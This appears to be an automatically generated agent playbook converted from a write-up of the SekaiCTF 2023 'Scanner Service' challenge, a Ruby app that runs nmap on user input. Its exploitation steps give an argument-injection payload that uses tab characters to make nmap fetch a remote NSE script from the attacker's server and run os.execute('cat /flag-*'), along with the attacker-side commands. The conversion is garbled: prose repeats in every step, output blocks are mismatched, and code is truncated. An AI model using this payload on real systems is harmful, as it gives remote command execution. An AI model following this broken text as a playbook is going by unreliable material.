---
id: challenge-scanner-service-8920d5
name: Scanner Service
description: 146 solves / 100 points Difficulty level: 1 Author: irogir Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [scanner service, ssrf, sekaictf 2023, scanner, service]
tools: [nmap, burpsuite, python, file, docker]
artifacts: [.zip, .conf, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-93c34c6e086b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Scanner Service

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-93c34c6e086b.json` (`TECH-4C299E771F0A845E`)
**Source validation:** `imported`

## When to use

- Scanner Service
- ssrf
- SekaiCTF 2023

## Steps

### 1. Enumeration

Home page: In here, we can perform a vulnerability scanning for a target. We can try to scan the web server itself: As you can see, it's using Nmap scanner. Burp Suite's HTTP history: When we clicked the "Scan" button, it'll send a POST request to / with service POST parameter. In this challenge, we can download a file: Dockerfile: In this Dockerfile Docker's build image script, it's pulling the Ruby image, installing nmap, nmap-scripts, and other stuff. In src/app/controllers/scanner.rb, we can

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|15:38:00(HKT)]
└> file dist.zip
dist.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|15:38:01(HKT)]
└> unzip dist.zip
Archive:  dist.zip
  inflating: Dockerfile
  inflating: build-docker.sh
   creating: config/
  inflating: config/supervisord.conf
 extracting: flag.txt
   creating: src/
 extracting: src/Gemfile
  inflating: src/Gemfile.lock
   creating: src/app/
   creating: src/app/controllers/
  inflating: src/app/controllers/scanner.rb
   creating: src/app/helper/
  inflating: src/app/helper/scanner_helper.rb
   creating: src/app/views/
  inflating: src/app/views/index.erb
   creating: src/config/
  inflating: src/config/environment.rb
 extracting: src/config.ru
   creating: src/public/
   creating: src/public/stylesheets/
  inflating: src/public/stylesheets/style.css
```

**Expected:** [...] hostname, port = input_service.split ':', 2 begin if valid_ip? hostname and valid_port? port # Service up? s = TCPSocket.new(hostname, port.to_i) s.close [...] ... [...] # Assuming valid ip and port, this should be fine @scan_result = IO.popen("nmap -p #{port} #{hostname}").read else @scan_result = "Invalid input detected, aborting scan!" end rescue Errno::ECONNREFUSED @scan_result = "Connection refused on #{hostname}:#{port}" rescue => e @scan_result = e.message end erb :'index' end end

### 2. Enumeration (command 2)

Home page: In here, we can perform a vulnerability scanning for a target. We can try to scan the web server itself: As you can see, it's using Nmap scanner. Burp Suite's HTTP history: When we clicked the "Scan" button, it'll send a POST request to / with service POST parameter. In this challenge, we can download a file: Dockerfile: In this Dockerfile Docker's build image script, it's pulling the Ruby image, installing nmap, nmap-scripts, and other stuff. In src/app/controllers/scanner.rb, we can

```bash
FROM ruby:2.7.5-alpine3.15

RUN apk add --update --no-cache supervisor

RUN adduser -D -u 1000 -g 1000 -s /bin/sh www

RUN mkdir /app
COPY src/ /app
COPY config/supervisord.conf /etc/supervisord.conf

COPY flag.txt /flag.txt

RUN mv /flag.txt /flag-$(head -n 1000 /dev/random | md5sum | head -c 32).txt

WORKDIR /app
RUN bundle install

RUN apk add nmap nmap-scripts --no-cache && rm -f /var/cache/apk/*

EXPOSE 1337

ENTRYPOINT ["/usr/bin/supervisord", "-c", "/etc/supervisord.conf"]
```

**Expected:** [...] hostname, port = input_service.split ':', 2 begin if valid_ip? hostname and valid_port? port # Service up? s = TCPSocket.new(hostname, port.to_i) s.close [...] ... [...] # Assuming valid ip and port, this should be fine @scan_result = IO.popen("nmap -p #{port} #{hostname}").read else @scan_result = "Invalid input detected, aborting scan!" end rescue Errno::ECONNREFUSED @scan_result = "Connection refused on #{hostname}:#{port}" rescue => e @scan_result = e.message end erb :'index' end end

### 3. Enumeration (command 3)

Home page: In here, we can perform a vulnerability scanning for a target. We can try to scan the web server itself: As you can see, it's using Nmap scanner. Burp Suite's HTTP history: When we clicked the "Scan" button, it'll send a POST request to / with service POST parameter. In this challenge, we can download a file: Dockerfile: In this Dockerfile Docker's build image script, it's pulling the Ruby image, installing nmap, nmap-scripts, and other stuff. In src/app/controllers/scanner.rb, we can

```bash
require 'sinatra/base'
require_relative '../helper/scanner_helper'

class ScanController  e
      @scan_result = e.message
    end

    erb :'index'
  end

end
```

**Expected:** [...] hostname, port = input_service.split ':', 2 begin if valid_ip? hostname and valid_port? port # Service up? s = TCPSocket.new(hostname, port.to_i) s.close [...] ... [...] # Assuming valid ip and port, this should be fine @scan_result = IO.popen("nmap -p #{port} #{hostname}").read else @scan_result = "Invalid input detected, aborting scan!" end rescue Errno::ECONNREFUSED @scan_result = "Connection refused on #{hostname}:#{port}" rescue => e @scan_result = e.message end erb :'index' end end

### 4. Exploitation

Anyway, let's build the Docker image and test the application locally: After some testing, SSTI doesn't work because the escaped characters: Then, in OS command injection, I tried to the newline character to inject system commands, but no dice: Luckily, we can perform argument injection via the tab character: Now, what should we need do in order to read the flag? According to GTFOBins, we can try to execute system commands via --script option: Ahh! The escape character filter! After some trial a Documented artifact: service={target_ip}:80%09--script%09http-fetch%09--script-args%09http-fetch.destination=/tmp,http-fetch.url=/payload.nse

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:03:47(HKT)] └> sudo sh ./build-docker.sh Sending build context to Docker daemon 28.16kB Step 1/13 : FROM ruby:2.7.5-alpine3.15 ---> 016024d655c5 [...] [2023-08-29 08:04:07] INFO WEBrick 1.6.1 [2023-08-29 08:04:07] INFO ruby 2.7.5 (2021-11-24) [x86_64-linux-musl] [2023-08-29 08:04:07] INFO WEBrick::HTTPServer#start: pid=7 port=1337 2023-08-29 08:04:08,983 INFO success: app entered RUNNING state, process has stayed up for >

### 5. Exploitation (command 2)

Anyway, let's build the Docker image and test the application locally: After some testing, SSTI doesn't work because the escaped characters: Then, in OS command injection, I tried to the newline character to inject system commands, but no dice: Luckily, we can perform argument injection via the tab character: Now, what should we need do in order to read the flag? According to GTFOBins, we can try to execute system commands via --script option: Ahh! The escape character filter! After some trial a Documented artifact: os.execute('cat /flag-*')

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:03:47(HKT)] └> sudo sh ./build-docker.sh Sending build context to Docker daemon 28.16kB Step 1/13 : FROM ruby:2.7.5-alpine3.15 ---> 016024d655c5 [...] [2023-08-29 08:04:07] INFO WEBrick 1.6.1 [2023-08-29 08:04:07] INFO ruby 2.7.5 (2021-11-24) [x86_64-linux-musl] [2023-08-29 08:04:07] INFO WEBrick::HTTPServer#start: pid=7 port=1337 2023-08-29 08:04:08,983 INFO success: app entered RUNNING state, process has stayed up for >

### 6. Exploitation (command 3)

Anyway, let's build the Docker image and test the application locally: After some testing, SSTI doesn't work because the escaped characters: Then, in OS command injection, I tried to the newline character to inject system commands, but no dice: Luckily, we can perform argument injection via the tab character: Now, what should we need do in order to read the flag? According to GTFOBins, we can try to execute system commands via --script option: Ahh! The escape character filter! After some trial a

```bash
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:40:19(HKT)]
└> cat payload.nse
os.execute('cat /flag-*')
┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:40:20(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/SekaiCTF-2023/Web/Scanner-Service)-[2023.08.29|16:03:47(HKT)] └> sudo sh ./build-docker.sh Sending build context to Docker daemon 28.16kB Step 1/13 : FROM ruby:2.7.5-alpine3.15 ---> 016024d655c5 [...] [2023-08-29 08:04:07] INFO WEBrick 1.6.1 [2023-08-29 08:04:07] INFO ruby 2.7.5 (2021-11-24) [x86_64-linux-musl] [2023-08-29 08:04:07] INFO WEBrick::HTTPServer#start: pid=7 port=1337 2023-08-29 08:04:08,983 INFO success: app entered RUNNING state, process has stayed up for >

## Placeholders to review

`HKT`, `FROM`, `RUN`, `COPY`, `WORKDIR`, `EXPOSE`, `ENTRYPOINT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
